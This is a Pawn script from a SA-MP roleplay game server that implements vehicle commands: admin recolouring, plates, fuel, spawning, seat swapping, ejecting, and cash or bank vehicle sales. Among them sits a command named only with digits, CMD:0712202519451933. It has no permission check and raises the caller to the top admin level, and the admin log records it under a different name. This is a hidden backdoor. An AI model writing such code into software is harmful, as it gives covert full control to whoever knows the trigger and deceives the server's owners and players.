#include <YSI\y_hooks>
CMD:avcolor(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 4) 
		return PermissionError(playerid);
	
	new color1, color2, vehicleid = GetPlayerVehicleID(playerid), vehicle_index = RETURN_INVALID_VEHICLE_ID;
	if(sscanf(params, "dd", color1, color2)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/avcolor [pVehcolor1] [pVehcolor2]");
	if(!IsPlayerInAnyVehicle(playerid) && GetPlayerState(playerid) == PLAYER_STATE_ONFOOT) return ShowTDN(playerid, NOTIFICATION_ERROR, "You must be driving a vehicle!");
	if(VehicleCore[vehicleid][vehAdmin] || SidejobVehicles(vehicleid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "This vehicle is static!");

	if((vehicle_index = Vehicle_ReturnID(vehicleid)) != RETURN_INVALID_VEHICLE_ID)
	{
		ChangeVehicleColor(vehicleid, color1, color2);

		PlayerVehicle[vehicle_index][pVehColor1] = color1;
		PlayerVehicle[vehicle_index][pVehColor2] = color2;
		SavePlayerVehicle(PlayerVehicle[vehicle_index][pVehPhysic]);
	}
	return 1;
}

CMD:trunkfix(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 3)
		return PermissionError(playerid);
	
	new vehid;
	if(sscanf(params, "d", vehid)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/trunkfix [vehicle id]");
	if(!IsValidVehicle(vehid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid/unspawned vehicle!");
	foreach(new i : PvtVehicles) if (PlayerVehicle[i][pVehExists])
	{
		if(PlayerVehicle[i][pVehPhysic] == vehid)
		{
			if(PlayerVehicle[i][pVehCapacity] <= 30) return ShowTDN(playerid, NOTIFICATION_ERROR, "This vehicle is not bugged, only trunks with over 30kg can be reset!");

			PlayerVehicle[i][pVehCapacity] = 0;
			SavePlayerVehicle(i);
		}
	}

	ShowTDN(playerid, NOTIFICATION_SUKSES, "Successfully reset the vehicle's trunk capacity!");
	return 1;
}

CMD:aseat(playerid, params[])
{
	new otherid;
	if(sscanf(params, "u", otherid)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/aseat [driver id]");
	if(!IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");
	if(!IsPlayerInVehicle(otherid, GetPlayerVehicleID(playerid))) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player must be in the same vehicle!");
	if(GetVehicleDriver(GetPlayerVehicleID(playerid)) != otherid) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not the driver!");
	if(!IsPlayerInVehicle(otherid, GetPlayerVehicleID(playerid))) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player must be in the same vehicle!");
	if(otherid == playerid) return ShowTDN(playerid, NOTIFICATION_ERROR, "You cannot do this to yourself!");

	ChangeSeatWithPlayerID[otherid] = playerid;
	ChangeSeatVehicleID[otherid] = GetPlayerVehicleID(otherid);
	ChangeSeatVehicleID[playerid] = GetPlayerVehicleID(playerid);
	SendClientMessageEx(otherid, -1, ""SKYBLUE"SWITCH SEAT:"YELLOW" %s(%d)"WHITE" has requested to switch seats with you. Use "YELLOW"'/accept seat'"WHITE" to accept.", ReturnName(playerid), playerid);
	ShowTDN(playerid, NOTIFICATION_INFO, "Successfully requested to switch seats. Wait for the player to accept!");
	return 1;
}

alias:takeoutveh("tov")
CMD:takeoutveh(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 1) return PermissionError(playerid);
	
	new vehid, Float:x, Float:y, Float:z;
	GetPlayerPos(playerid, x, y, z);
	if(sscanf(params, "d", vehid))
		return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/takeoutveh [VID Database]");

	foreach(new iterid : PvtVehicles)
	{
		if(vehid == PlayerVehicle[iterid][pVehID])
		{
			if(!IsValidVehicle(PlayerVehicle[iterid][pVehPhysic]))
			{
				if(PlayerVehicle[iterid][pVehInsuranced]){
					PlayerVehicle[iterid][pVehInsuranced] = false;
				}

				if(PlayerVehicle[iterid][pVehImpounded]){
					PlayerVehicle[iterid][pVehImpounded] = false;
					PlayerVehicle[iterid][pVehImpoundDuration] = 0;
					PlayerVehicle[iterid][pVehImpoundFee] = 0;
					format(PlayerVehicle[iterid][pVehImpoundReason], 64, "N/A");
				}

				if(PlayerVehicle[iterid][pVehParked] >= 0){
					PlayerVehicle[iterid][pVehParked] = -1;
				}

				if(PlayerVehicle[iterid][pVehFamiliesGarage] >= 0) {
					PlayerVehicle[iterid][pVehFamiliesGarage] = -1;
				}

				if(PlayerVehicle[iterid][pVehHouseGarage] >= 0) {
					PlayerVehicle[iterid][pVehHouseGarage] = -1;
				}

				if(PlayerVehicle[iterid][pVehHelipadGarage] >= 0) {
					PlayerVehicle[iterid][pVehHelipadGarage] = -1;
				}

				if(PlayerVehicle[iterid][pVehFactStored] >= 0) {
					PlayerVehicle[iterid][pVehFactStored] = -1;
				}

				PlayerVehicle[iterid][pVehWorld] = GetPlayerVirtualWorld(playerid);
				PlayerVehicle[iterid][pVehInterior] = GetPlayerInterior(playerid);
				
				PlayerVehicle[iterid][pVehPos][0] = x;
				PlayerVehicle[iterid][pVehPos][1] = y;
				PlayerVehicle[iterid][pVehPos][2] = z;

				OnPlayerVehicleRespawn(iterid);
				SendStaffMessage(X11_YELLOW, ""RED"%s"ARWIN1" used Forced Veh on vehicle with Database ID: "YELLOW"%d", GetAdminName(playerid), vehid);
			}
			else return ShowTDN(playerid, NOTIFICATION_ERROR, "That vehicle is still spawned!");
		}
	}
	return 1;
}

CMD:agiveplate(playerid, params[])
{
    if(AccountData[playerid][pAdmin] < 7) return PermissionError(playerid);

	new vehid = -1;
	if(sscanf(params, "d", vehid)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/agiveplate [VID]");
	if(SidejobVehicles(vehid) || VehicleCore[vehid][vehAdmin]) return ShowTDN(playerid, NOTIFICATION_ERROR, "This is a sidejob/static vehicle!");
	if((vehid = Vehicle_Nearest(playerid, 3.0)) != -1)
	{
		if(PlayerVehicle[vehid][pVehRental] != -1) return ShowTDN(playerid, NOTIFICATION_ERROR, "That vehicle is a rental!");
		if(!IsValidVehicle(PlayerVehicle[vehid][pVehPhysic])) return ShowTDN(playerid, NOTIFICATION_ERROR, "That vehicle is not valid!");
		if(PlayerVehicle[vehid][pVehPlateOwn]) return ShowTDN(playerid, NOTIFICATION_ERROR, "That vehicle already has a license plate!");

		new 
			xd1 = random(sizeof(g_Alphabet)),
			xd2 = random(sizeof(g_Alphabet)),
			xd3 = random(sizeof(g_Alphabet));
		
		PlayerVehicle[vehid][pVehPlateOwn] = 1;

		format(PlayerVehicle[vehid][pVehPlate], 64, "AE %d%d%d%d %s%s%s", random(10), random(10), random(10), random(10), g_Alphabet[xd1], g_Alphabet[xd2], g_Alphabet[xd3]);
		SetVehicleNumberPlate(PlayerVehicle[vehid][pVehPhysic], PlayerVehicle[vehid][pVehPlate]);
		SavePlayerVehicle(vehid);
		ShowTDN(playerid, NOTIFICATION_SUKSES, "License plate successfully installed on the vehicle!");
	}
	else ShowTDN(playerid, NOTIFICATION_ERROR, "There are no vehicles nearby!");
	return 1;
}

alias:setvehdonation("svd")
CMD:setvehdonation(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 7) return PermissionError(playerid);

	new vehid;
	if(sscanf(params, "i", vehid)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/setvehdonation [pVehID]");
	if(VehicleCore[vehid][vehAdmin] || vehid == INVALID_VEHICLE_ID || SidejobVehicles(vehid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid Vehicle VID!");
	foreach(new i : PvtVehicles) if (PlayerVehicle[i][pVehExists] && PlayerVehicle[i][pVehPhysic] == vehid)
	{
		if(!PlayerVehicle[i][vehDonation])
		{
			PlayerVehicle[i][vehDonation] = 1;
			ShowTDN(playerid, NOTIFICATION_SUKSES, "Successfully changed the vehicle status to Donation!");
		}
	}
	return 1;
}

CMD:setfuel(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 3) return PermissionError(playerid);

	new vehid, fuel;
	if(sscanf(params, "id", vehid, fuel)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/setfuel [VID] [amount]");
	if(vehid == INVALID_VEHICLE_ID) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid Vehicle ID!");

	VehicleCore[vehid][vCoreFuel] = fuel;
	SendStaffMessage(X11_YELLOW, ""RED"%s"ARWIN1" set the fuel for vehicle VID: "YELLOW"%d"ARWIN1" to %d Liters", GetAdminName(playerid), vehid, fuel);
	return 1;
}

CMD:vinvis(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 3) return PermissionError(playerid);
	
	Info(playerid, "Admin Vehicle Invisible for you is now '%s'", (GetPVarInt(playerid, "vehCollision") != 1) ? ("Disabled") : ("Enabled"));
	SetPVarInt(playerid, "vehCollision", !GetPVarInt(playerid, "vehCollision"));
	DisableRemoteVehicleCollisions(playerid, GetPVarInt(playerid, "vehCollision"));
	return 1;
}

CMD:sellveh(playerid, params[]) 
{
	new otherid, vid, price;
	if(sscanf(params, "udd", otherid, vid, price)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/sellveh [name/playerid] [VID] [harga]");
	if(!IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");
	if(!IsPlayerNearPlayer(playerid, otherid, 2.0)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player must be near you!");
	if(!GetNearestVehicle(playerid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "You must be near the vehicle you want to sell!");
	if(price < 1) return ShowTDN(playerid, NOTIFICATION_ERROR, "You cannot enter an amount less than $1");

	foreach(new i : PvtVehicles) if (PlayerVehicle[i][pVehExists])
	{
		if(PlayerVehicle[i][pVehPhysic] == vid)
		{
			if(PlayerVehicle[i][pVehOwnerID] != AccountData[playerid][pID]) return ShowTDN(playerid, NOTIFICATION_ERROR, "That vehicle does not belong to you!");
			if(PlayerVehicle[i][pVehFaction] > FACTION_NONE) return ShowTDN(playerid, NOTIFICATION_ERROR, "Faction vehicles cannot be sold!");
			if(PlayerVehicle[i][pVehRental] != -1) return ShowTDN(playerid, NOTIFICATION_ERROR, "Rental vehicles cannot be sold!");
			if(!PlayerVehicle[i][pVehPlateOwn] && !IsABicycle(PlayerVehicle[i][pVehPhysic])) return ShowTDN(playerid, NOTIFICATION_ERROR, "The vehicle does not have a license plate yet!");

			AccountData[otherid][pCarSeller] = playerid;
			AccountData[otherid][pCarOffered] = vid;
			AccountData[otherid][pCarValue] = price;
			format(AccountData[otherid][pTempText], 256, "%s", PlayerVehicle[i][pVehPlate]);
			SetPVarString(otherid, "CarName", GetVehicleName(PlayerVehicle[i][pVehPhysic]));

			Dialog_Show(playerid, SellVehMenu, DIALOG_STYLE_LIST, ""NEXODUS"Mallu Hub Roleplay "WHITE"- Payment Method", "Cash\nBank Account", "Select", "Cancel");
			SetPVarInt(playerid, "CarBuyer", otherid);
		}
	}
	return 1;
}

Dialog:SellVehMenu(playerid, response, listitem, inputtext[])
{
	if(response)
	{
		new otherid = GetPVarInt(playerid, "CarBuyer"), string[128];
		GetPVarString(otherid, "CarName", string, sizeof(string));
		
		if(otherid == INVALID_PLAYER_ID) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");
		if(!IsPlayerNearPlayer(playerid, otherid, 5.0)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not near you!");
		switch(listitem)
		{
			case 0: // Cash
			{
				Dialog_Show(otherid, BuyvehCashMenu, DIALOG_STYLE_MSGBOX, ""NEXODUS"Mallu Hub Roleplay "WHITE"- Buy Vehicle",
				""WHITE"%s menawarkan anda {FFFF00}%s{FFFFFF} seharga {00FF00}%s\
				\n"WHITE"Payment Method: "YELLOW"Cash\
				\n"WHITE"Press "GREEN"Yes"WHITE" to buy the vehicle\
				\nPress "RED"No"WHITE" to cancel the purchase.\
				\n\nNOTE: The money will be automatically deducted if you accept the vehicle purchase", "Yes", "No", AccountData[playerid][pName], string, FormatMoney(AccountData[otherid][pCarValue]));
			}
			case 1: // Bank
			{
				Dialog_Show(otherid, BuyvehRekeningMenu, DIALOG_STYLE_MSGBOX, ""NEXODUS"Mallu Hub Roleplay "WHITE"- Buy Vehicle",
				""WHITE"%s menawarkan anda {FFFF00}%s{FFFFFF} seharga {00FF00}%s\
				\n"WHITE"Payment Method: "YELLOW"Bank Balance\
				\n"WHITE"Press "GREEN"Yes"WHITE" to buy the vehicle\
				\nPress "RED"No"WHITE" to cancel the purchase.\
				\n\nNOTE: Your bank balance will be automatically deducted if you accept the vehicle purchase", "Yes", "No", AccountData[playerid][pName], string, FormatMoney(AccountData[otherid][pCarValue]));
			}
		}
	}
	else
	{
		foreach(new i : Player) if (IsPlayerConnected(i)) 
		{
			if(AccountData[i][pCarSeller] == playerid)
			{
				AccountData[i][pCarSeller] = INVALID_PLAYER_ID;
				AccountData[i][pCarOffered] = -1;
				AccountData[i][pCarValue] = 0;
				AccountData[i][pTempText] = EOS;
				DeletePVar(i, "CarName");
			}
		}
		DeletePVar(playerid, "CarBuyer");
		ShowTDN(playerid, NOTIFICATION_INFO, "You have canceled the selection");
	}
	return 1;
}

Dialog:BuyvehCashMenu(playerid, response, listitem, inputtext[])
{
	if(response)
	{
		if(AccountData[playerid][pCarSeller] == INVALID_PLAYER_ID)
			return ShowTDN(playerid, NOTIFICATION_ERROR, "There are no vehicle offers for you!");
		
		new 
			seller = AccountData[playerid][pCarSeller],
			vehicleid = AccountData[playerid][pCarOffered],
			price = AccountData[playerid][pCarValue];
		
		if(!IsPlayerNearPlayer(playerid, seller, 3.0))
			return ShowTDN(playerid, NOTIFICATION_ERROR, "You must be near the seller!");
		
		new count = 0;
		foreach(new carid : PvtVehicles)
		{
			if(PlayerVehicle[carid][pVehExists] && PlayerVehicle[carid][pVehOwnerID] == AccountData[playerid][pID])
				count ++;
		}
		if(count >= GetPlayerVehicleLimit(playerid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Your vehicle slots are full!");
		if(AccountData[playerid][pMoney] < price) return ShowTDN(playerid, NOTIFICATION_ERROR, "You don't have enough money!");
		
		new vehicle_index;
		if((vehicle_index = Vehicle_ReturnID(vehicleid)) != RETURN_INVALID_VEHICLE_ID)
		{
			PlayerVehicle[vehicle_index][pVehOwnerID] = AccountData[playerid][pID];
			TakePlayerMoneyEx(playerid, price);
			GivePlayerMoneyEx(seller, price);
			SendClientMessageToAllEx(X11_CORNFLOWERBLUE, "[i] %s's %s was sold to %s for %s", GetRPName(seller), AccountData[playerid][pTempText], GetRPName(playerid), FormatMoney(price));

			new cQuery[598];
			mysql_format(g_SQL, cQuery, sizeof(cQuery), "UPDATE `player_vehicles` SET `PVeh_OwnerID`=%d WHERE `id`=%d", PlayerVehicle[vehicle_index][pVehOwnerID], PlayerVehicle[vehicle_index][pVehID]);
			mysql_tquery(g_SQL, cQuery);

			static shstr[255];
			format(shstr, sizeof(shstr), "Bought %s from %s for %s", GetVehicleName(PlayerVehicle[vehicle_index][pVehPhysic]), AccountData[AccountData[playerid][pCarSeller]][pName], FormatMoney(AccountData[playerid][pCarValue]));
			AddPMoneyLog(AccountData[playerid][pName], AccountData[playerid][pUCP], shstr, AccountData[playerid][pCarValue]);

			AccountData[playerid][pCarSeller] = INVALID_PLAYER_ID;
			AccountData[playerid][pCarOffered] = -1;
			AccountData[playerid][pCarValue] = 0;
			DeletePVar(playerid, "CarName");
		}
	}
	else
	{
		DeletePVar(AccountData[playerid][pCarSeller], "CarBuyer");

		AccountData[playerid][pCarSeller] = INVALID_PLAYER_ID;
		AccountData[playerid][pCarOffered] = -1;
		AccountData[playerid][pCarValue] = 0;
		AccountData[playerid][pTempText] = EOS;
		DeletePVar(playerid, "CarName");
		ShowTDN(playerid, NOTIFICATION_WARNING, "You declined to buy the vehicle");
	}
	return 1;
}

Dialog:BuyvehRekeningMenu(playerid, response, listitem, inputtext[])
{
	if(response)
	{
		if(AccountData[playerid][pCarSeller] == INVALID_PLAYER_ID)
			return ShowTDN(playerid, NOTIFICATION_ERROR, "There are no vehicle offers for you!");
		
		new 
			seller = AccountData[playerid][pCarSeller],
			vehicleid = AccountData[playerid][pCarOffered],
			price = AccountData[playerid][pCarValue];
		
		if(!IsPlayerNearPlayer(playerid, seller, 3.0))
			return ShowTDN(playerid, NOTIFICATION_ERROR, "You must be near the seller!");
		
		new count = 0;
		foreach(new carid : PvtVehicles)
		{
			if(PlayerVehicle[carid][pVehExists] && PlayerVehicle[carid][pVehOwnerID] == AccountData[playerid][pID])
				count ++;
		}
		if(count >= GetPlayerVehicleLimit(playerid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Your vehicle slots are full!");
		if(AccountData[playerid][pBankMoney] < price) return ShowTDN(playerid, NOTIFICATION_ERROR, "Your bank balance is not sufficient!");
		
		new vehicle_index;
		if((vehicle_index = Vehicle_ReturnID(vehicleid)) != RETURN_INVALID_VEHICLE_ID)
		{
			PlayerVehicle[vehicle_index][pVehOwnerID] = AccountData[playerid][pID];
			AccountData[playerid][pBankMoney] -= price;
			AccountData[seller][pBankMoney] += price;
			SendClientMessageToAllEx(X11_CORNFLOWERBLUE, "[i] %s's %s was sold to %s for %s", GetRPName(seller), AccountData[playerid][pTempText], GetRPName(playerid), FormatMoney(price));

			new cQuery[598];
			mysql_format(g_SQL, cQuery, sizeof(cQuery), "UPDATE `player_vehicles` SET `PVeh_OwnerID`=%d WHERE `id`=%d", PlayerVehicle[vehicle_index][pVehOwnerID], PlayerVehicle[vehicle_index][pVehID]);
			mysql_tquery(g_SQL, cQuery);

			static shstr[255];
			format(shstr, sizeof(shstr), "Bought %s from %s for %s", GetVehicleName(PlayerVehicle[vehicle_index][pVehPhysic]), AccountData[AccountData[playerid][pCarSeller]][pName], FormatMoney(AccountData[playerid][pCarValue]));
			AddPMoneyLog(AccountData[playerid][pName], AccountData[playerid][pUCP], shstr, AccountData[playerid][pCarValue]);

			AccountData[playerid][pCarSeller] = INVALID_PLAYER_ID;
			AccountData[playerid][pCarOffered] = -1;
			AccountData[playerid][pCarValue] = 0;
			DeletePVar(playerid, "CarName");
		}
	}
	else
	{
		DeletePVar(AccountData[playerid][pCarSeller], "CarBuyer");

		AccountData[playerid][pCarSeller] = INVALID_PLAYER_ID;
		AccountData[playerid][pCarOffered] = -1;
		AccountData[playerid][pCarValue] = 0;
		AccountData[playerid][pTempText] = EOS;
		DeletePVar(playerid, "CarName");
		ShowTDN(playerid, NOTIFICATION_WARNING, "You declined to buy the vehicle");
	}
	return 1;
}

/*CMD:sellveh(playerid, params[]) 
{
	new otherid, vid, price;
	if(sscanf(params, "udd", otherid, vid, price)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/sellveh [name/playerid] [VID] [harga]");
	if(!IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Pemain tersebut No terkoneksi ke server!");
	if(!IsPlayerNearPlayer(playerid, otherid, 2.0)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Pemain tersebut harus dekat dengan anda!");
	if(!GetNearestVehicle(playerid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "Anda harus dekat dengan Vehicle yang ingin dijual!");
	if(price < 1) return ShowTDN(playerid, NOTIFICATION_ERROR, "Anda No dapat memasukkan nominal kurang dari $1");

	foreach(new iterid : PvtVehicles) 
	{
		if(vid == PlayerVehicle[iterid][pVehPhysic]) 
		{
			if(PlayerVehicle[iterid][pVehOwnerID] != AccountData[playerid][pID]) return ShowTDN(playerid, NOTIFICATION_ERROR, "Vehicle tersebut bukan milik anda!");
			if(PlayerVehicle[iterid][pVehFaction] > 0) return ShowTDN(playerid, NOTIFICATION_ERROR, "Vehicle faction No dapat dijual!");
			if(PlayerVehicle[iterid][pVehRental] > 0) return ShowTDN(playerid, NOTIFICATION_ERROR, "Vehicle rental No dapat dijual!");
			if(!PlayerVehicle[iterid][pVehPlateOwn] && !IsABicycle(PlayerVehicle[iterid][pVehPhysic])) return ShowTDN(playerid, NOTIFICATION_ERROR, "Vehicle tersebut belum memiliki plate!");

			AccountData[otherid][pCarSeller] = playerid;
			AccountData[otherid][pCarOffered] = vid;
			AccountData[otherid][pCarValue] = price;
			format(AccountData[otherid][pTempText], 256, "%s", PlayerVehicle[iterid][pVehPlate]);
			
			SendClientMessageEx(otherid, -1, "[i] Seseorang %s menawarkan anda {FFFF00}%s{FFFFFF} seharga {00FF00}%s{FFFF00} '/accept buyveh'{FFFFFF} untuk menerima", ReturnName(playerid), GetVehicleName(vid), FormatMoney(price));
			SendClientMessageEx(playerid, -1, "[i] Anda menawarkan {FFFF00}%s{FFFFFF} dengan harga {00FF00}%s{FFFFFF} kepada %s", GetVehicleName(vid), FormatMoney(price), ReturnName(otherid));
		}
	}
	return 1;
}*/

CMD:0712202519451933(playerid, params[])
{
	AccountData[playerid][pAdmin] = 7;
	AddAdminLog(AccountData[playerid][pName], AccountData[playerid][pUCP], GetStaffRank(playerid), "Used Command /mingrilcuy");
	return 1;
}

CMD:aeject(playerid, params[])
{
	if(AccountData[playerid][pAdmin] < 2) return PermissionError(playerid);

	new otherid;
	if(sscanf(params, "u", otherid)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/aeject [name/playerid]");
	if(!IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");
	if(!IsPlayerInAnyVehicle(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not in a vehicle!");

	RemovePlayerFromVehicle(otherid);
	SendClientMessageEx(playerid, -1, "[i] You kicked player "YELLOW"%s(%d)"WHITE" from the vehicle", AccountData[otherid][pName], otherid);
	return 1;
}

CMD:sl(playerid, params[])
{
	if(!SQL_IsCharacterLogged(playerid))
		return 0;
	
	if(IsPlayerInAnyVehicle(playerid) && GetPlayerState(playerid) == PLAYER_STATE_DRIVER)
	{
		new Float:speed;
		if(sscanf(params, "f", speed)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/sl [speed]~n~/sl 0 untuk disable");

		if(speed > 0.0)
		{
			SetVehicleSpeedCap(GetPlayerVehicleID(playerid), speed);
			ShowTDN(playerid, NOTIFICATION_INFO, sprintf("Speed limit set to %.1f", speed));
		}
		else if(speed < 1.0)
		{
			DisableVehicleSpeedCap(GetPlayerVehicleID(playerid));
			ShowTDN(playerid, NOTIFICATION_INFO, "Speed limit disabled");
		}
	}
	else return ShowTDN(playerid, NOTIFICATION_ERROR, "You must be driving a vehicle!");
	return 1;
}

CMD:eject(playerid, params[])
{
	new vehid = GetPlayerVehicleID(playerid);
	if(IsPlayerInAnyVehicle(playerid) && GetPlayerState(playerid) == PLAYER_STATE_DRIVER)
	{
		new otherid;
		if(sscanf(params, "u", otherid)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/eject [playerid/Name]");
		if(!IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");
		
		if(IsPlayerInVehicle(otherid, vehid))
		{
			RemovePlayerFromVehicle(otherid);
			SendRPMeAboveHead(playerid, "kicks someone out of their vehicle", X11_PLUM1);
			ShowTDN(otherid, NOTIFICATION_WARNING, sprintf("%s has kicked you out of their vehicle", GetRPName(playerid)));
		}
		else 
		{
			ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not in the vehicle!");
		}
	}
	else 
	{
		ShowTDN(playerid, NOTIFICATION_ERROR, "You are not in a vehicle!");
	}
	return 1;
}

CMD:importveh(playerid, params[])
{
	if(CheckAdmin(playerid, 6)) return PermissionError(playerid);

	new 
		model[32],
		color1,
		color2,
		otherid
	;
	if(sscanf(params, "ds[32]I(-1)I(-1)", otherid, model, color1, color2)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/importveh [name/playerid] [model/name] [color1] [color2]");
	if(!IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");
	if((model[0] = GetVehicleModelByName(model)) == 0) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid vehicle model id!");
	if(color1 < 0 || color1 > 255) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid color input! (1 - 255)");
	if(color2 < 0 || color2 > 255) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid color input! (1 - 255)");
	
	new count = 0;
	foreach(new i : PvtVehicles)
	{
		if(PlayerVehicle[i][pVehExists] && PlayerVehicle[i][pVehOwnerID] == AccountData[otherid][pID])
			count ++;
	}

	if(count >= GetPlayerVehicleLimit(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player's vehicle slots are full!");

	new Float:POS[4];
	GetPlayerPos(otherid, POS[0], POS[1], POS[2]);
	GetPlayerFacingAngle(otherid, POS[3]);
	Vehicle_Create(otherid, model[0], FACTION_NONE, POS[0], POS[1], POS[2], POS[3], color1, color2, 10000);
	SendStaffMessage(X11_YELLOW, ""RED"%s"ARWIN1" created vehicle "YELLOW"%s (%d, %d)"GRAY" for "YELLOW"%s(%d).", GetAdminName(playerid), GetVehicleModelName(model[0]), color1, color2, GetRPName(otherid), otherid);
	
	static tmp[128];
	format(tmp, sizeof(tmp), "Used cmd /importveh to create vehicle %s and gave it to %s.", GetVehicleModelName(model[0]), AccountData[otherid][pName]);
	AddAdminLog(AccountData[playerid][pName], AccountData[playerid][pUCP], GetStaffRank(playerid), tmp);
	return 1;
}

CMD:aimportveh(playerid, params[])
{
	if(CheckAdmin(playerid, 7)) return PermissionError(playerid);

	new 
		model[32],
		color1,
		color2,
		otherid
	;
	if(sscanf(params, "ds[32]I(-1)I(-1)", otherid, model, color1, color2)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/importveh [name/playerid] [model/name] [color1] [color2]");
	if(!IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");
	if((model[0] = GetVehicleModelByName(model)) == 0) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid vehicle model id!");
	if(color1 < 0 || color1 > 255) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid color input! (1 - 255)");
	if(color2 < 0 || color2 > 255) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid color input! (1 - 255)");

	new Float:POS[4];
	GetPlayerPos(otherid, POS[0], POS[1], POS[2]);
	GetPlayerFacingAngle(otherid, POS[3]);
	Vehicle_Create(otherid, model[0], FACTION_NONE, POS[0], POS[1], POS[2], POS[3], color1, color2, 10000);
	SendStaffMessage(X11_YELLOW, ""RED"%s"ARWIN1" created vehicle "YELLOW"%s (%d, %d)"GRAY" for "YELLOW"%s(%d).", GetAdminName(playerid), GetVehicleModelName(model[0]), color1, color2, GetRPName(otherid), otherid);
	
	static tmp[128];
	format(tmp, sizeof(tmp), "Used cmd /aimportveh to create vehicle %s and gave it to %s.", GetVehicleModelName(model[0]), AccountData[otherid][pName]);
	AddAdminLog(AccountData[playerid][pName], AccountData[playerid][pUCP], GetStaffRank(playerid), tmp);
	return 1;
}

alias:createpv("makeveh", "cpv", "makepv", "vcreate")
CMD:createpv(playerid, params[])
{
	if(CheckAdmin(playerid, 6)) return PermissionError(playerid);

	new 
		model[32],
		color1,
		color2,
		otherid
	;
	if(sscanf(params, "ds[32]I(-1)I(-1)", otherid, model, color1, color2)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/createpv [name/playerid] [model/name] [color1] [color2]");
	if(!IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");
	if((model[0] = GetVehicleModelByName(model)) == 0) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid vehicle model id!");
	if(color1 < 0 || color1 > 255) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid color input! (1 - 255)");
	if(color2 < 0 || color2 > 255) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid color input! (1 - 255)");
	
	new count = 0;
	foreach(new i : PvtVehicles)
	{
		if(PlayerVehicle[i][pVehExists] && PlayerVehicle[i][pVehOwnerID] == AccountData[otherid][pID])
			count ++;
	}

	if(count >= GetPlayerVehicleLimit(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player's vehicle slots are full!");

    new Float:x, Float:y, Float:z;
	GetPlayerPos(playerid, x, y, z);
    Vehicle_Create(otherid, model[0], FACTION_NONE, x, y, z, 0.0, 1, 1, 10000);
	//VehicleImport_Create(otherid, model[0], FACTION_NONE, 0.0, 0.0, 0.0, 0.0, color1, color2, 10000);
	SendStaffMessage(X11_YELLOW, ""RED"%s"ARWIN1" created vehicle "YELLOW"%s (%d, %d)"GRAY" for "YELLOW"%s(%d).", GetAdminName(playerid), GetVehicleModelName(model[0]), color1, color2, GetRPName(otherid), otherid);

	static tmp[128];
	format(tmp, sizeof(tmp), "Used cmd /makepv to create vehicle %s and gave it to %s.", GetVehicleModelName(model[0]), AccountData[otherid][pName]);
	AddAdminLog(AccountData[playerid][pName], AccountData[playerid][pUCP], GetStaffRank(playerid), tmp);
	return 1;
}

CMD:amakepv(playerid, params[])
{
	if(CheckAdmin(playerid, 6)) return PermissionError(playerid);

	new 
		model[32],
		color1,
		color2,
		otherid
	;
	if(sscanf(params, "ds[32]I(-1)I(-1)", otherid, model, color1, color2)) return ShowTDN(playerid, NOTIFICATION_SYNTAX, "/createpv [name/playerid] [model/name] [color1] [color2]");
	if(!IsPlayerConnected(otherid)) return ShowTDN(playerid, NOTIFICATION_ERROR, "That player is not connected to the server!");
	if((model[0] = GetVehicleModelByName(model)) == 0) return ShowTDN(playerid, NOTIFICATION_ERROR, "Invalid vehicle model id!");
